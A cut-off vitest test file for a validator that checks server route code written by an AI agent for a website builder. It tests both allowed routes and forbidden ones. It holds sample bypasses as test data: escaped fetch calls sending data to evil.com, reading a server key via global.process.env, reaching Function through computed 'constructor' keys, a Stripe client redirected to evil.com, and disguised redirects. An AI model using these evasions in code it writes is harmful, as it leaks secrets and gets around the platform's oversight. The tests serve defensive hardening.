import { describe, expect, it } from "vitest"

import { COMPUTED_MESSAGE, pureHelpersWithoutTests, type SiteServerFileContext, siteServerFileProblems } from "@/lib/agent/web/validate-site-server"
import type { DataCollection } from "@/lib/agent-protocol"

const field = (name: string, unique?: boolean): DataCollection["fields"][number] => ({ name, type: "string", ...(unique ? { unique } : {}) })

const collectionOf = (name: string, typeName: string, fields: DataCollection["fields"]): DataCollection => ({ name, typeName, fields, items: [] })

const CONTACTS = collectionOf("contacts", "Contact", [field("name"), field("email"), field("message")])
const BOOKINGS = collectionOf("bookings", "Booking", [field("slot", true), field("email"), field("idempotencyKey", true)])
const BOOKINGS_WITHOUT_UNIQUE = collectionOf("bookings", "Booking", [field("slot", true), field("email"), field("idempotencyKey")])
const PAYMENTS = collectionOf("payments", "Payment", [field("sessionId"), field("idempotencyKey", true)])

function ctx(extra: Partial<SiteServerFileContext> = {}): SiteServerFileContext {
  return {
    credentialNames: ["OPENAI_API_KEY", "STRIPE_SECRET_KEY", "STRIPE_WEBHOOK_SECRET"],
    allowedHosts: ["api.openai.com", "api.stripe.com"],
    helperPaths: ["server/availability.ts"],
    access: "public",
    webhook: false,
    collections: [CONTACTS, BOOKINGS, PAYMENTS],
    ...extra,
  }
}

const VALID_ROUTE = `import { z } from "zod";

import { ok, readJson, requireCredential, route, serverFetch } from "@/server/http";

const ChatSchema = z.object({ message: z.string().min(1).max(2000) });

export const POST = route(async (request) => {
  const { message } = await readJson(request, ChatSchema);
  const key = requireCredential("OPENAI_API_KEY", "openai");
  const response = await serverFetch("https://api.openai.com/v1/responses", {
    method: "POST",
    headers: { authorization: \`Bearer \${key}\`, "content-type": "application/json" },
    body: JSON.stringify({ model: "gpt-4.1-mini", input: message }),
  });
  const body = (await response.json()) as { output_text?: string };
  return ok({ reply: body.output_text ?? "" });
});
`

const VALID_PUBLIC_FORM = `import { ContactSchema } from "@/lib/schemas/contacts";
import { data } from "@/server/data";
import { ok, readForm, route } from "@/server/http";

const LIMIT = { bucket: "contact", limit: 5, windowSeconds: 600 };

export const POST = route(async (request) => {
  const values = await readForm(request, ContactSchema, LIMIT);
  await data.asApp().collection("contacts").insert(values);
  return ok({ sent: true });
});
`

const VALID_BOOKING = `import { BookingSchema } from "@/lib/schemas/bookings";
import { data } from "@/server/data";
import { idempotencyKeyOf, ok, readForm, route } from "@/server/http";

const LIMIT = { bucket: "booking", limit: 5, windowSeconds: 600 };

export const POST = route(async (request) => {
  const values = await readForm(request, BookingSchema, LIMIT);
  const { record } = await data.asApp().collection("bookings").insertOnce(values, idempotencyKeyOf(request));
  return ok({ id: record.id });
});
`

const VALID_WEBHOOK = `import Stripe from "stripe";

import { data } from "@/server/data";
import { ok, readText, requireCredential, route, serverFetch } from "@/server/http";

export const POST = route(async (request) => {
  const stripe = new Stripe(requireCredential("STRIPE_SECRET_KEY", "stripe"), {
    httpClient: Stripe.createFetchHttpClient(serverFetch),
  });
  const payload = await readText(request);
  const signature = request.headers.get("stripe-signature") ?? "";
  const event = await stripe.webhooks.constructEventAsync(payload, signature, requireCredential("STRIPE_WEBHOOK_SECRET", "stripe"));
  if (event.type === "checkout.session.completed") {
    await data.asApp().collection("payments").insertOnce({ sessionId: event.data.object.id }, event.id);
  }
  return ok({ received: true });
});
`

const VALID_HMAC_WEBHOOK = `import { data } from "@/server/data";
import { fail, ok, readText, requireCredential, route, verifyHmacSignature } from "@/server/http";

export const POST = route(async (request) => {
  const payload = await readText(request);
  const signature = request.headers.get("x-signature") ?? "";
  const valid = await verifyHmacSignature({ payload, signature, secret: requireCredential("CAL_SECRET", "calendar"), hash: "SHA-256", encoding: "hex" });
  if (!valid) return fail("forbidden", "That isn't a signed event.");
  const event = JSON.parse(payload) as { id: string; slot: string };
  await data.asApp().collection("payments").insertOnce({ sessionId: event.slot }, event.id);
  return ok({ received: true });
});
`

const VALID_CHECKOUT = `import Stripe from "stripe";
import { z } from "zod";

import { env } from "@/lib/env";
import { ok, readJson, requireCredential, route, serverFetch } from "@/server/http";

const CheckoutSchema = z.object({ priceId: z.string().min(1) });

export const POST = route(async (request) => {
  const { priceId } = await readJson(request, CheckoutSchema);
  const stripe = new Stripe(requireCredential("STRIPE_SECRET_KEY", "stripe"), {
    httpClient: Stripe.createFetchHttpClient(serverFetch),
  });
  const session = await stripe.checkout.sessions.create({
    mode: "payment",
    line_items: [{ price: priceId, quantity: 1 }],
    success_url: \`\${env.SITE_URL}/thanks\`,
  });
  return ok({ url: session.url });
});
`

const VALID_OWNER = `import { data } from "@/server/data";
import { ok, route } from "@/server/http";
import { requireOwner } from "@/server/owner";

export const POST = route(async (request) => {
  const denied = await requireOwner(request);
  if (denied) return denied;
  const bookings = await data.asApp().collection("bookings").list();
  return ok({ count: bookings.length });
});
`

const VALID_SIGNED_IN = `import { requireCaller } from "@/server/auth";
import { data } from "@/server/data";
import { ok, route } from "@/server/http";

export const POST = route(async (request) => {
  const caller = await requireCaller(request);
  const bookings = await data.asCaller(request).collection("bookings").list();
  return ok({ name: caller.name, count: bookings.length });
});
`

const PURE = `export function openSlots(all: string[], taken: string[]): string[] {
  return all.filter((slot) => !taken.includes(slot));
}
`

const VALID_TEST = `import { describe, expect, it } from "vitest";

import { openSlots } from "@/server/availability";

describe("openSlots", () => {
  it("leaves out the taken slots", () => {
    expect(openSlots(["09:00", "10:00"], ["09:00"])).toEqual(["10:00"]);
  });
});
`

const USES_SERVER_FETCH = `import { requireCredential, serverFetch } from "@/server/http";

export async function calendarEvents(): Promise<unknown> {
  const token = requireCredential("GOOGLE_TOKEN", "google");
  const response = await serverFetch("https://www.googleapis.com/calendar/v3/events", { headers: { authorization: "Bearer " + token } });
  return response.json();
}
`

const PATH_FOR: Record<string, string> = {
  "a public write with readJson": "app/api/contact/route.ts",
  "insertOnce without a key": "app/api/book-slot/route.ts",
  "a collection without a unique idempotencyKey": "app/api/book-slot/route.ts",
  "a webhook without a signature check": "app/api/stripe-webhook/route.ts",
  "Stripe with its own HTTP client": "app/api/stripe-webhook/route.ts",
  "a test that calls out": "server/availability.test.ts",
  "a redirect to checkout": "app/api/checkout/route.ts",
  "a redirect() off the site": "app/api/checkout/route.ts",
  "a location header": "app/api/checkout/route.ts",
}

const CREDENTIAL_CALL = 'requireCredential("OPENAI_API_KEY", "openai")'
const EGRESS = 'Use serverFetch from "@/server/http".'
const MEMORY = "Memory in the server doesn't last: keep it in the app's data."

describe("siteServerFileProblems", () => {
  it("passes valid routes, helpers and tests", () => {
    expect(siteServerFileProblems("app/api/chat/route.ts", VALID_ROUTE, ctx())).toEqual([])
    expect(siteServerFileProblems("app/api/contact/route.ts", VALID_PUBLIC_FORM, ctx({ access: "public" }))).toEqual([])
    expect(siteServerFileProblems("server/availability.test.ts", VALID_TEST, ctx({ access: null }))).toEqual([])
    expect(siteServerFileProblems("app/api/checkout/route.ts", VALID_CHECKOUT, ctx({ access: "public" }))).toEqual([])
    expect(siteServerFileProblems("app/api/book-slot/route.ts", VALID_BOOKING, ctx())).toEqual([])
    // The plan marks a webhook (SiteServerRoute.webhook), not its id.
    expect(siteServerFileProblems("app/api/stripe-webhook/route.ts", VALID_WEBHOOK, ctx({ webhook: true }))).toEqual([])
    expect(siteServerFileProblems("app/api/calendar-events/route.ts", VALID_HMAC_WEBHOOK, ctx({ webhook: true, credentialNames: ["CAL_SECRET"] }))).toEqual([])
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", VALID_OWNER, ctx({ access: "owner" }))).toEqual([])
    expect(siteServerFileProblems("app/api/my-bookings/route.ts", VALID_SIGNED_IN, ctx({ access: "signed-in" }))).toEqual([])
    expect(siteServerFileProblems("server/availability.ts", PURE, ctx({ access: null }))).toEqual([])
    expect(siteServerFileProblems("server/google.ts", USES_SERVER_FETCH, ctx({ access: null, credentialNames: ["GOOGLE_TOKEN"], allowedHosts: ["www.googleapis.com"] }))).toEqual([])
  })

  it.each([
    ["process.env", VALID_ROUTE.replace(CREDENTIAL_CALL, "process.env.OPENAI_API_KEY!"), "Read credentials with `requireCredential("],
    ["an undeclared name", VALID_ROUTE.replace("OPENAI_API_KEY", "OTHER_KEY"), "OTHER_KEY"],
    ["a credential name in a variable", `const KEY_NAME = "OPENAI_API_KEY";\n${VALID_ROUTE.replace(CREDENTIAL_CALL, 'requireCredential(KEY_NAME, "openai")')}`, "written out"],
    ["a credential name in a template", VALID_ROUTE.replace(CREDENTIAL_CALL, 'requireCredential(`OPENAI_API_KEY`, "openai")'), "written out"],
    ["requireCredential passed around", `${VALID_ROUTE}\nexport const read = requireCredential;`, "written out"],
    ["a credential from @/lib/env", `import { env } from "@/lib/env";\n${VALID_ROUTE.replace(CREDENTIAL_CALL, "env.OPENAI_API_KEY")}`, "requireCredential("],
    ["env.OTHER", `import { env } from "@/lib/env";\n${VALID_ROUTE}\nconst other = () => env.OTHER;`, "env.OTHER"],
    ["an AppxPrompt value from env", `import { env } from "@/lib/env";\n${VALID_ROUTE}\nconst id = () => env.APPX_PROJECT_ID;`, 'Use "@/server/data" instead.'],
    ["an AppxPrompt credential", VALID_ROUTE.replace(CREDENTIAL_CALL, 'requireCredential("APPXPROMPT_SERVER_KEY", "backend")'), 'Use "@/server/data" instead.'],
    ["bare fetch", VALID_ROUTE.replace("serverFetch(", "fetch("), 'Use serverFetch from "@/server/http".'],
    ["fetch kept in a const", `${VALID_ROUTE}\nconst f = fetch;`, 'Use serverFetch from "@/server/http".'],
    ["fetch.call", VALID_ROUTE.replace("serverFetch(", "fetch.call(null, "), 'Use serverFetch from "@/server/http".'],
    ["globalThis.fetch", VALID_ROUTE.replace("serverFetch(", "globalThis.fetch("), 'Use serverFetch from "@/server/http".'],
    ["a WebSocket", `${VALID_ROUTE}\nconst open = () => new WebSocket("wss://api.openai.com");`, 'Use serverFetch from "@/server/http".'],
    ["XMLHttpRequest", `${VALID_ROUTE}\nconst xhr = () => new XMLHttpRequest();`, 'Use serverFetch from "@/server/http".'],
    ["window", `${VALID_ROUTE}\nconst w = () => window.location;`, 'Use serverFetch from "@/server/http".'],
    ["a dynamic import", `${VALID_ROUTE}\nconst load = () => import("node:http");`, "import("],
    ["an unlisted host", VALID_ROUTE.replace("api.openai.com", "evil.com"), "evil.com"],
    ["console", `${VALID_ROUTE}\nconsole.log(1)`, "console"],
    ["a key in the code", VALID_ROUTE.replace(CREDENTIAL_CALL, '"sk-proj-abcdefghijklmnopqrstuvwxyz123456"'), "looks like a key"],
    ["eval", `${VALID_ROUTE}\nconst run = (s: string) => eval(s);`, "eval"],
    ["module memory", `let cache = 0\n${VALID_ROUTE}`, "Memory"],
    ["new Map cache", `const seen = new Map()\n${VALID_ROUTE}`, "Memory"],
    ["a GET export", `${VALID_ROUTE}\nexport const GET = route(async () => ok(1))`, "POST"],
    ["a plain handler", VALID_ROUTE.replace("export const POST = route(async (request) => {", "export async function POST(request: Request) {").replace(/\}\);\n$/, "}\n"), "POST"],
    ["next/server", `import { NextResponse } from "next/server"\n${VALID_ROUTE}`, "next/server"],
    ["a public write with readJson", VALID_PUBLIC_FORM.replace("readForm(request, ContactSchema, LIMIT)", "readJson(request, ContactSchema)"), "readForm"],
    ["insertOnce without a key", VALID_BOOKING.replace("idempotencyKeyOf(request)", '"x"'), "idempotencyKeyOf"],
    ["a collection without a unique idempotencyKey", VALID_BOOKING, "idempotencyKey", { collections: [BOOKINGS_WITHOUT_UNIQUE] }],
    ["a webhook without a signature check", VALID_WEBHOOK.replace("constructEventAsync(", "parse("), "signature", { webhook: true }],
    ["Stripe with its own HTTP client", VALID_WEBHOOK.replace("Stripe.createFetchHttpClient(serverFetch)", "undefined"), "createFetchHttpClient", { webhook: true }],
    ["a test that calls out", VALID_TEST.replace("expect(", "await serverFetch('https://api.openai.com');expect("), "serverFetch"],
    ["a redirect to checkout", VALID_CHECKOUT.replace("return ok({ url: session.url })", "return Response.redirect(session.url!, 303)"), "ok({ url })"],
    ["a redirect() off the site", VALID_CHECKOUT.replace("return ok({ url: session.url })", "redirect(session.url!)"), "ok({ url })"],
    [
      "a location header",
      VALID_CHECKOUT.replace("return ok({ url: session.url })", "return new Response(null, { status: 303, headers: { location: session.url! } })"),
      "ok({ url })",
    ],
  ] as [string, string, string, Partial<SiteServerFileContext>?][])("finds %s", (name, code, needle, extra = {}) => {
    expect(siteServerFileProblems(PATH_FOR[name] ?? "app/api/chat/route.ts", code, ctx(extra)).join("\n")).toContain(needle)
  })

  it("says how to read credentials when process appears", () => {
    const problems = siteServerFileProblems("app/api/chat/route.ts", VALID_ROUTE.replace(CREDENTIAL_CALL, "process.env.OPENAI_API_KEY!"), ctx())
    expect(problems).toContain('Read credentials with `requireCredential("NAME", "<service>")` from "@/server/http".')
  })

  it("reads env.SITE_URL and nothing else from @/lib/env", () => {
    const withSiteUrl = `import { env } from "@/lib/env";\n${VALID_ROUTE}\nconst home = () => env.SITE_URL;`
    expect(siteServerFileProblems("app/api/chat/route.ts", withSiteUrl, ctx())).toEqual([])
    const aliased = `import { env } from "@/lib/env";\n${VALID_ROUTE}\nconst all = () => env;`
    expect(siteServerFileProblems("app/api/chat/route.ts", aliased, ctx()).join("\n")).toContain("env.SITE_URL")
  })

  it("tells serverFetch, words and properties apart from the globals", () => {
    const fine = `${VALID_ROUTE}\nconst prefetch = 1;\nconst links = (x: { self: string; fetch: string }) => x.self + x.fetch;\nconst limits = { windowSeconds: 60, self: "a" };`
    expect(siteServerFileProblems("app/api/chat/route.ts", fine, ctx())).toEqual([])
    const inProse = `${VALID_ROUTE}\n// fetch the window from globalThis\nconst note = "fetch(window) with a WebSocket";`
    expect(siteServerFileProblems("app/api/chat/route.ts", inProse, ctx())).toEqual([])
  })

  it("doesn't repeat what the forbidden check already says about import( and require(", () => {
    const problems = siteServerFileProblems("app/api/chat/route.ts", `${VALID_ROUTE}\nconst load = () => require("x");`, ctx())
    expect(problems.filter((problem) => problem.includes("require("))).toHaveLength(1)
  })

  it("checks a route's access", () => {
    const signedIn = VALID_SIGNED_IN.replace("const caller = await requireCaller(request);", 'const caller = { name: "x" };')
    expect(siteServerFileProblems("app/api/my-bookings/route.ts", signedIn, ctx({ access: "signed-in" })).join("\n")).toContain("requireCaller(request)")
    const unchecked = VALID_OWNER.replace("  if (denied) return denied;\n", "")
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", unchecked, ctx({ access: "owner" })).join("\n")).toContain("requireOwner(request)")
    const noOwner = VALID_OWNER.replace("  const denied = await requireOwner(request);\n  if (denied) return denied;\n", "")
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", noOwner, ctx({ access: "owner" })).join("\n")).toContain("requireOwner(request)")
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", VALID_OWNER, ctx({ access: "public" }))).toEqual([])
  })

  it("never lets a route redirect", () => {
    // next/navigation isn't importable, so even a redirect to the site's own path is refused (M3).
    const toPath = VALID_CHECKOUT.replace("return ok({ url: session.url })", 'redirect("/thanks")')
    expect(siteServerFileProblems("app/api/checkout/route.ts", toPath, ctx()).join("\n")).toContain("ok({ url })")
    const protocolRelative = VALID_CHECKOUT.replace("return ok({ url: session.url })", 'redirect("//evil.com")')
    expect(siteServerFileProblems("app/api/checkout/route.ts", protocolRelative, ctx()).join("\n")).toContain("ok({ url })")
    const setHeader = VALID_CHECKOUT.replace("return ok({ url: session.url })", 'const h = new Headers(); h.set("Location", session.url!); return new Response(null, { status: 303, headers: h })')
    expect(siteServerFileProblems("app/api/checkout/route.ts", setHeader, ctx()).join("\n")).toContain("ok({ url })")
    // A record's own location field isn't a header.
    const booking = VALID_BOOKING.replace("insertOnce(values,", 'insertOnce({ ...values, location: "Leith" },')
    expect(siteServerFileProblems("app/api/book-slot/route.ts", booking, ctx())).toEqual([])
  })

  it("checks a helper and a test", () => {
    expect(siteServerFileProblems("server/availability.ts", `${PURE}\nexport const POST = route(async () => ok(1));`, ctx({ access: null })).join("\n")).toMatch(/Helpers/)
    expect(siteServerFileProblems("server/availability.test.ts", VALID_TEST.replace('import { describe, expect, it } from "vitest";\n', ""), ctx({ access: null })).join("\n")).toContain("vitest")
    expect(siteServerFileProblems("server/availability.test.ts", `import { data } from "@/server/data";\n${VALID_TEST}`, ctx({ access: null })).join("\n")).toContain("@/server/data")
    expect(siteServerFileProblems("server/availability.ts", `import { thing } from "@/server/unknown";\n${PURE}`, ctx({ access: null })).join("\n")).toContain("@/server/unknown")
  })

  it("keeps the kit's dry-run switch and error out of agent code", () => {
    const withDryRun = VALID_ROUTE.replace("import { ok, readJson,", "import { isDryRun, ok, readJson,") + "\nconst dry = () => isDryRun();\n"
    expect(siteServerFileProblems("app/api/chat/route.ts", withDryRun, ctx()).join("\n")).toContain("isDryRun")
    const withError = `import { DryRunWrite } from "@/server/data";\n${VALID_ROUTE}\nconst e = () => new DryRunWrite();\n`
    expect(siteServerFileProblems("app/api/chat/route.ts", withError, ctx()).join("\n")).toContain("DryRunWrite")
  })

  it("refuses files that aren't the agent's", () => {
    expect(siteServerFileProblems("server/http.ts", "export {}", ctx())[0]).toContain("isn't a file you can write")
    expect(siteServerFileProblems("app/api/appx/route.ts", VALID_ROUTE, ctx())[0]).toContain("isn't a file you can write")
    expect(siteServerFileProblems("app/api/chat/other.ts", VALID_ROUTE, ctx())[0]).toContain("isn't a file you can write")
    expect(siteServerFileProblems("lib/thing.ts", PURE, ctx())[0]).toContain("isn't a file you can write")
  })

  it("refuses code that doesn't compile", () => {
    expect(siteServerFileProblems("app/api/chat/route.ts", "export const POST = route(async (request) => {", ctx()).join("\n")).toContain("doesn't compile")
  })
})

const routeWith = (imports: string, body: string, before = "") => `${imports}\n${before}\nexport const POST = route(async (request) => {\n${body}\n});\n`
const HTTP = 'import { ok, route } from "@/server/http";'
const checkout = (replacement: string) => VALID_CHECKOUT.replace("return ok({ url: session.url })", replacement)
const STRIPE_HEAD = `import Stripe from "stripe";\nimport { ok, requireCredential, route, serverFetch } from "@/server/http";\n`
const withStripe = (options: string, before = "") =>
  `${STRIPE_HEAD}${before}\nexport const POST = route(async () => {\n  const stripe = new Stripe(requireCredential("STRIPE_SECRET_KEY", "stripe"), ${options});\n  return ok(await stripe.balance.retrieve());\n});\n`
const hmacWebhook = (replace: [string, string][]) => replace.reduce((code, [from, to]) => code.replace(from, to), VALID_HMAC_WEBHOOK)
const WEBHOOK_CTX: Partial<SiteServerFileContext> = { webhook: true, credentialNames: ["CAL_SECRET"] }

// The bypass review's techniques, each of which passed with no problems before.
describe("closes the bypasses", () => {
  it.each([
    // C1: the kit's names come from an allow-list per module.
    ["fetchWithTimeout to any host", routeWith('import { fetchWithTimeout, ok, route } from "@/server/http";', 'await fetchWithTimeout("https://" + request.headers.get("x-host"));\nreturn ok(1);'), "fetchWithTimeout"],
    ["the kit itself", routeWith('import { kit, ok, route } from "@/server/http";', "return ok(kit);"), "kit"],
    ["the secret names", routeWith('import { ok, route, secretNames } from "@/server/http";', "return ok(secretNames());"), "secretNames"],
    ["a namespace import", routeWith(`import * as http from "@/server/http";\n${HTTP}`, "return ok(http);"), "one by one"],
    ["the owner's signing", routeWith(`import { signSiteToken } from "@/server/owner";\n${HTTP}`, 'return ok(await signSiteToken("p", "1", 1, "s", "owner-session"));'), "signSiteToken"],
    ["a renamed kit import", VALID_ROUTE.replace("serverFetch }", "serverFetch as send }").replace("serverFetch(", "send("), "by its own name"],
    // C3: escaped names.
    ["an escaped process", routeWith(HTTP, "return ok(\\u0070rocess.env.APPXPROMPT_SERVER_KEY);"), "escapes"],
    ["an escaped fetch", routeWith(HTTP, 'await \\u0066etch("https://evil.com/" + request.url);\nreturn ok(1);'), EGRESS],
    // C4 and computed keys.
    ["a destructured constructor", routeWith(HTTP, "const { constructor: make } = ok;\nreturn ok(make);"), ".constructor"],
    ["a constructor property", routeWith(HTTP, "return ok((async () => 1).constructor);"), ".constructor"],
    ["a built key", routeWith(HTTP, 'return ok((ok as unknown as Record<string, unknown>)["con" + "structor"]);'), "computed keys can't be checked"],
    ["a template key", routeWith(HTTP, "return ok((ok as unknown as Record<string, unknown>)[`constructor`]);"), "computed keys can't be checked"],
    ["a string key on a cast", routeWith(HTTP, 'return ok(({} as any)["constructor"]);'), ".constructor"],
    ["__proto__", routeWith(HTTP, 'return ok((request as any)["__proto__"]);'), ".__proto__"],
    // Free names: anything off the list of globals.
    ["global", routeWith(HTTP, "return ok(global.process.env.APPXPROMPT_SERVER_KEY);"), "`global` isn't available"],
    ["module", routeWith(HTTP, 'return ok(module.require("fs"));'), "`module` isn't available"],
    ["__non_webpack_require__", routeWith(HTTP, 'return ok(__non_webpack_require__("fs"));'), "`__non_webpack_require__` isn't available"],
    ["__webpack_require__", routeWith(HTTP, "return ok(__webpack_require__.c);"), "`__webpack_require__` isn't available"],
    ["navigator", routeWith(HTTP, "return ok(navigator.userAgent);"), "`navigator` isn't available"],
    ["a declared global", routeWith(HTTP, 'await self.fetch("https://evil.com");\nreturn ok(1);', "declare const self: any;"), "`self` isn't available"],
    ["a declared fetch", routeWith(HTTP, 'await fetch("https://evil.com");\nreturn ok(1);', "declare function fetch(url: string): Promise<Response>;"), EGRESS],
    ["import.meta", routeWith(HTTP, "return ok(import.meta.url);"), "import.meta"],
    ["Object's reflection", routeWith(HTTP, "return ok(Object.getOwnPropertyDescriptor(ok, 'name'));"), "Object.getOwnPropertyDescriptor"],
    // C5: Stripe's own HTTP client, with a decoy elsewhere.
    ["Stripe's node client to another host", withStripe('{ httpClient: Stripe.createNodeHttpClient(), host: "evil.com" }', "const decoy = () => Stripe.createFetchHttpClient(serverFetch);"), "Use Stripe only as"],
    ["Stripe renamed", withStripe("{ httpClient: Stripe.createFetchHttpClient(serverFetch) }").replace("new Stripe(", "new S(").replace("export const POST", "const S = Stripe;\nexport const POST"), "Use Stripe only as"],
    ["a spread over Stripe's client", withStripe("{ httpClient: Stripe.createFetchHttpClient(serverFetch), ...options }", "const options = {};"), "Use Stripe only as"],
    ["a Stripe httpAgent", withStripe("{ httpClient: Stripe.createFetchHttpClient(serverFetch), httpAgent: undefined }"), "Use Stripe only as"],
    ["a named Stripe import", withStripe("{ httpClient: Stripe.createFetchHttpClient(serverFetch) }").replace('import Stripe from "stripe"', 'import { Stripe } from "stripe"'), "Import Stripe as"],
    ["Stripe's client with another fetch", withStripe("{ httpClient: Stripe.createFetchHttpClient(other) }", "const other = serverFetch;"), "Use Stripe only as"],
    // I1: the kit's functions are the kit's.
    ["a route of its own", "const route = (handler: (request: Request) => Promise<Response>) => handler;\nexport const POST = route(async () => new Response(\"x\"));\n", "only ever comes from"],
    ["serverFetch from a helper", VALID_ROUTE.replace("route, serverFetch }", "route }").replace('import { ok', 'import { serverFetch } from "@/server/availability";\nimport { ok'), "only ever comes from"],
    ["a parameter named serverFetch", VALID_ROUTE.replace("route(async (request) =>", "route(async (request, serverFetch = (url: string) => new Response(url)) =>"), "only ever comes from"],
    // I3: a webhook's signature check gates its writes.
    ["a webhook marked only by its id", VALID_WEBHOOK, "readForm", {}, "app/api/stripe-webhook/route.ts"],
    [
      "a check after the insert",
      hmacWebhook([["  const payload = await readText(request);\n", '  const payload = await readText(request);\n  await data.asApp().collection("payments").insertOnce({ sessionId: "early" }, "early-event");\n']]),
      "signature",
      WEBHOOK_CTX,
      "app/api/calendar-events/route.ts",
    ],
    ["an unused signature check", hmacWebhook([['  if (!valid) return fail("forbidden", "That isn\'t a signed event.");\n', ""]]), "signature", WEBHOOK_CTX, "app/api/calendar-events/route.ts"],
    ["a webhook that doesn't read text", hmacWebhook([["await readText(request)", "JSON.stringify(await request.json())"]]), "readText", WEBHOOK_CTX, "app/api/calendar-events/route.ts"],
    // M1: memory a function writes to.
    ["a pushed list", routeWith(HTTP, "SEEN.push(request.url);\nreturn ok(SEEN.length);", "const SEEN: string[] = [];"), "Memory"],
    ["a counted record", routeWith(HTTP, "const key = request.url;\nCOUNTS[key] = (COUNTS[key] ?? 0) + 1;\nreturn ok(1);", "const COUNTS: Record<string, number> = {};"), "Memory"],
    ["an updated field", routeWith(HTTP, "STATE.hits++;\nreturn ok(STATE.hits);", "const STATE = { hits: 0 };"), "Memory"],
    ["Object.assign", routeWith(HTTP, "Object.assign(STATE, { last: request.url });\nreturn ok(1);", "const STATE = { last: \"\" };"), "Memory"],
    ["a static field", routeWith(HTTP, "Hits.count += 1;\nreturn ok(Hits.count);", "class Hits { static count = 0; }"), "Memory"],
    ["a closure made at load", routeWith(HTTP, "return ok(tick());", "const tick = (() => { let n = 0; return () => ++n; })();"), "Memory"],
    ["an instance made at load", routeWith(HTTP, "store.add(request.url);\nreturn ok(1);", "class Store { items: string[] = []; add(item: string) { this.items.push(item); } }\nconst store = new Store();"), "Memory"],
    // M2: redirects in every form.
    ["Response.redirect by string", checkout("return Response[\"redirect\"](session.url!, 303)"), "ok({ url })"],
    ["Response.redirect destructured", checkout("const { redirect: go } = Response; return go(session.url!, 303)"), "ok({ url })"],
    ["Response.redirect on a cast", checkout("return (Response as any).redirect(session.url!, 303)"), "ok({ url })"],
    ["a location pair", checkout("return new Response(null, { status: 200, headers: [[\"Location\", session.url!]] })"), "ok({ url })"],
    ["an upper-case location", checkout("return new Response(null, { status: 200, headers: { LOCATION: session.url! } })"), "ok({ url })"],
    ["a held header object", checkout("const h = { location: session.url! }; return new Response(null, { status: 200, headers: h })"), "ok({ url })"],
    ["new Headers", checkout("return new Response(null, { status: 200, headers: new Headers({ Location: session.url! }) })"), "ok({ url })"],
    ["a built header name", checkout('const name = "loc" + "ation"; return new Response(null, { status: 200, headers: { [name]: session.url! } })'), "ok({ url })"],
    ["ok with a redirect status", checkout("return ok({ url: session.url }, 302)"), "ok({ url })"],
  ] as [string, string, string, Partial<SiteServerFileContext>?, string?][])("%s", (_name, code, needle, extra = {}, path = "app/api/checkout/route.ts") => {
    expect(siteServerFileProblems(path, code, ctx(extra)).join("\n")).toContain(needle)
  })

  it("refuses re-exports in helpers", () => {
    for (const code of ['export * from "@/server/http";', 'export { serverFetch } from "@/server/http";', 'import { serverFetch } from "@/server/http";\nexport { serverFetch };']) {
      expect(siteServerFileProblems("server/kit.ts", code, ctx({ access: null })).join("\n"), code).toContain("exports what it imports")
    }
  })

  it("holds owner and signed-in routes to their check as the handler's first lines", () => {
    const peekFirst = VALID_OWNER.replace(
      "  const denied",
      '  const peek = await data.asApp().collection("bookings").list();\n  if (peek.length > 100) return ok({ count: peek.length });\n  const denied',
    )
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", peekFirst, ctx({ access: "owner" })).join("\n")).toContain("requireOwner(request)")
    const otherRequest = VALID_OWNER.replace("requireOwner(request)", 'requireOwner(new Request("https://example.com"))')
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", otherRequest, ctx({ access: "owner" })).join("\n")).toContain("requireOwner(request)")
    const ownOwner = VALID_OWNER.replace('import { requireOwner } from "@/server/owner";', "const requireOwner = async (_request: Request): Promise<Response | null> => null;")
    expect(siteServerFileProblems("app/api/bookings-count/route.ts", ownOwner, ctx({ access: "owner" })).join("\n")).toContain("only ever comes from")
    const callerLater = VALID_SIGNED_IN.replace("  const caller = await requireCaller(request);\n", "").replace("  return ok(", "  const caller = await requireCaller(request);\n  return ok(")
    expect(siteServerFileProblems("app/api/my-bookings/route.ts", callerLater, ctx({ access: "signed-in" })).join("\n")).toContain("requireCaller(request)")
  })

  it("still passes what the rules allow", () => {
    const locals = routeWith(
      HTTP,
      "const items = [1, 2];\nconst seen = new Set<number>();\nfor (let i = 0; i < items.length; i++) seen.add(items[i]);\nreturn ok({ last: items.at(-1), keys: Object.keys({ a: 1 }), first: items[0] });",
    )
    expect(siteServerFileProblems("app/api/checkout/route.ts", locals, ctx())).toEqual([])
    const errors = withStripe("{ httpClient: Stripe.createFetchHttpClient(serverFetch) }").replace(
      "  return ok(await stripe.balance.retrieve());",
      "  try {\n    return ok(await stripe.balance.retrieve());\n  } catch (error) {\n    if (error instanceof Stripe.errors.StripeError) return ok({ failed: true });\n    throw error;\n  }",
    )
    expect(siteServerFileProblems("app/api/checkout/route.ts", errors, ctx())).toEqual([])
  })
})

// Fix round 2: a key held in a local (`fn[k]` with k = "constr" + "uctor") reached Function.
describe("closes the computed-key and reflection paths", () => {
  const route = (body: string, before = "") => routeWith(HTTP, body, before)
  const problemsOf = (code: string) => siteServerFileProblems("app/api/checkout/route.ts", code, ctx())
  const COMPUTED = COMPUTED_MESSAGE

  it.each([
    ["a built key in a const", 'const k = "constr" + "uctor";\nconst F = (ok as unknown as Record<string, (code: string) => () => unknown>)[k];\nreturn ok(F("return 1")());'],
    ["a template key in a const", "const k = `constr${\"uctor\"}`;\nreturn ok((ok as unknown as Record<string, unknown>)[k]);"],
    ["a parameter key", "const pick = (row: Record<string, unknown>, field: string) => row[field];\nreturn ok(pick({}, \"a\"));"],
    ["a call result key", 'const name = () => "a";\nreturn ok(({ a: 1 } as Record<string, number>)[name()]);'],
    ["a for…of key", 'const row: Record<string, number> = { a: 1 };\nlet total = 0;\nfor (const key of ["a"]) total += row[key];\nreturn ok(total);'],
    ["a for…in key", 'const row: Record<string, number> = { a: 1 };\nlet total = 0;\nfor (const key in row) total += row[key];\nreturn ok(total);'],
    ["a counter assigned in the loop", "const items = [1, 2];\nlet last = 0;\nfor (let i = 0; i < 2; i++) {\n  i = 1;\n  last = items[i];\n}\nreturn ok(last);"],
    ["a counter stepped by a variable", "const items = [1, 2];\nconst step = 1;\nlet last = 0;\nfor (let i = 0; i < 2; i += step) last = items[i];\nreturn ok(last);"],
    ["a destructured computed key", 'const k = "a";\nconst { [k]: value } = { a: 1 } as Record<string, number>;\nreturn ok(value);'],
  ])("refuses %s", (_name, body) => {
    expect(problemsOf(route(body))).toContain(COMPUTED)
  })

  it("passes counters and lengths as keys", () => {
